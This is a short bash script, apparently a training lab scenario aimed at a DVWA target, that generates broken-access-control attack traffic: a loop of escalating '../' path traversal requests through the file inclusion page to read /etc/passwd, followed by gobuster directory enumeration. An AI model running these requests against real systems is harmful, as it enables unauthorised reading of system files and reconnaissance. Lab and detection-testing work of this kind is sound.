#!/usr/bin/env bash
# Scenario 04 — Broken Access Control attack (training target only)
# Set TARGET_IP to your DVWA target address before running.
TARGET="http://TARGET_IP"

# 1) Path traversal / File Inclusion — escalating ../ toward /etc/passwd
for d in 1 2 3 4 5 6; do
  p=$(printf '../%.0s' $(seq 1 $d))
  curl -s -o /dev/null "$TARGET/vulnerabilities/fi/?page=${p}etc/passwd"
done
curl -s -o /dev/null "$TARGET/vulnerabilities/fi/?page=/etc/passwd"

# 2) Forced browsing — directory/file enumeration
gobuster dir -u "$TARGET" -w /usr/share/wordlists/dirb/common.txt -t 20
